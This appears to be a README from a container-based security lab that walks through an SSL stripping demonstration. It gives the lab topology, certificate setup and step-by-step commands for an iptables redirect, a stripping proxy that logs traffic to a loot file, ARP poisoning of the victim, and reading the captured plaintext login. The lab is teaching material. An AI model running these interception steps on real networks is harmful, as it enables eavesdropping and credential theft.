# SSL Stripping

This document describes the environment prerequisites and the attack procedure
for the SSL stripping demonstration.

## Topology

| Device | Address | Network |
|---|---|---|
| Attacker | `10.10.10.2` | Internal |
| Victim | `10.10.10.3` | Internal |
| Gateway | `10.10.10.4` / `10.10.11.4` | Connects both networks |
| SSL Server | `10.10.11.6` | External |

The victim reaches the SSL Server through the gateway. The victim client needs to start with HTTP at `10.10.11.6`; the server redirects requests to HTTPS on port 443.

## Start the environment

From the repository root, build and start the containers:

```powershell
.\lab.ps1 build
```

Compose creates the lab root CA, signs a server certificate, and installs the public root certificate into the victim and attacker system trust stores. The CA private key is mounted only in the SSL Server container. The HTTPS server needs to be started through:

```powershell
docker exec -it ssl-server python3 -u /app/simulation/ssl_server.py
```

## Certificates

`infrastructure/ssl/generate-certificate.sh` creates the lab root CA if it does not already exist, then generates and signs a new SSL Server certificate. The named Compose volumes `ssl-ca-private` and `ssl-ca-public` preserve the CA across container recreation. The server certificate is regenerated when the SSL Server container starts.

To remove the CA and create a fresh one on the next build:

```powershell
docker compose -f infrastructure/docker-compose.yml down -v
.\lab.ps1 build
```

## How the attack works

Normally the victim upgrades to HTTPS and its certificate check guarantees it is
talking to the real server, so a man-in-the-middle cannot read the traffic. SSL 
stripping bypasses this by preventing the victim from ever upgrading to HTTPS, 
rather than breaking or faking the encryption. The victim keeps talking to the 
real server, but only ever over plaintext.
```
victim  --plain HTTP-->  ssl_stripping.py  --real HTTPS-->  SSL server (10.10.11.6)
```

The proxy is two-faced: plaintext HTTP toward the victim, genuine HTTPS toward the
server. The victim's data (including the login password) is therefore readable at
the attacker and is written to the loot file. Three pieces make this happen:

- `ssl_stripping.py`: the proxy. Listens on `:8080`, relays each request to the
  server over HTTPS, rewrites `https://` to `http://` in replies, and logs every
  request to `/data/loot/ssl_strip_loot.jsonl`.
- ARP poisoning (`tools/arp_poisoning`): redirects the victim's traffic to the
  attacker by impersonating the gateway.
- `iptables` redirect: diverts the victim's intercepted HTTP (port 80) into the
  proxy on port 8080.

## Running the attack

Prerequisites: the lab is built (`.\lab.ps1 build`) and the HTTPS server is running
(`docker exec -it ssl-server python3 -u /app/simulation/ssl_server.py`).

A fresh build already copies `ssl_stripping.py` to `/app/ssl_stripping.py` in the
attacker container (see the Dockerfile). During development you can hot-copy edits
without a rebuild:

```powershell
docker cp "SSL Stripping/ssl_stripping.py" attacker:/app/ssl_stripping.py
```

### 1. Baseline (optional)

Run the victim normally first and confirm every request reports `SECURE`:

```powershell
docker exec -it victim python3 -u /app/simulation/client.py --scenario https --once --interval 1
```

### 2. Set up the redirect on the attacker

`iptables` is not yet baked into the image, so install it at runtime and add the
rule (see *Limitations* below):

```powershell
docker exec attacker sh -c "apt-get update && apt-get install -y iptables"
docker exec attacker iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-ports 8080
```

### 3. Start the strip proxy (own window, leave running)

```powershell
docker exec -it attacker python3 -u /app/ssl_stripping.py
```

Expect: `SSL stripping proxy on 0.0.0.0:8080 -> https://10.10.11.6:443`.

### 4. Poison the victim's ARP cache (own window, leave running)

```powershell
docker exec victim ip neigh flush all
docker exec -it attacker python3 /app/tools/arp_poisoning/__main__.py
```

Trigger discovery so the tool locks onto the victim/gateway pair:

```powershell
docker exec victim ping -c 2 10.10.10.4
```

Confirm the poisoning. The gateway (`10.10.10.4`) should now show the attacker's
MAC address:

```powershell
docker exec victim ip neigh show
```

### 5. Run the victim and observe the strip

```powershell
docker exec -it victim python3 -u /app/simulation/client.py --scenario https --once --interval 1
```

Every request should now report `HTTP -> INSECURE (plaintext!)` instead of `SECURE`,
while still returning normal HTTP 200 responses, so the victim does not notice.

## Verification

Read the captured loot on the attacker:

```powershell
docker exec attacker sh -c "cat /data/loot/ssl_strip_loot.jsonl"
```

The `POST /login` entry contains the username and password in plaintext, proving the
credentials crossed the wire unencrypted. The successful result is the contrast
between the baseline (`SECURE`) and attack (`INSECURE`) runs of the identical client
command.

## Cleanup

Stop the proxy and ARP tool with `Ctrl+C` (the ARP tool restores the victim's cache
on exit). If the tool was not exited cleanly, reset the victim manually:

```powershell
docker exec victim ip neigh flush all
docker exec victim ping -c 1 10.10.10.4
docker exec victim ip neigh show   # 10.10.10.4 should no longer show the attacker MAC
```

To tear the whole lab down:

```powershell
.\lab.ps1 down
```

## Limitations / TODO

- The `iptables` package and the redirect rule are applied at runtime and are lost on
  rebuild. For a permanent setup they should be added to `infrastructure/Dockerfile`
  (install `iptables`) and to the attacker's startup/orchestration.
- The upstream server is hardcoded to `10.10.11.6` because the lab has a single HTTPS
  target. A general transparent proxy would recover the original destination via
  `SO_ORIGINAL_DST` instead.
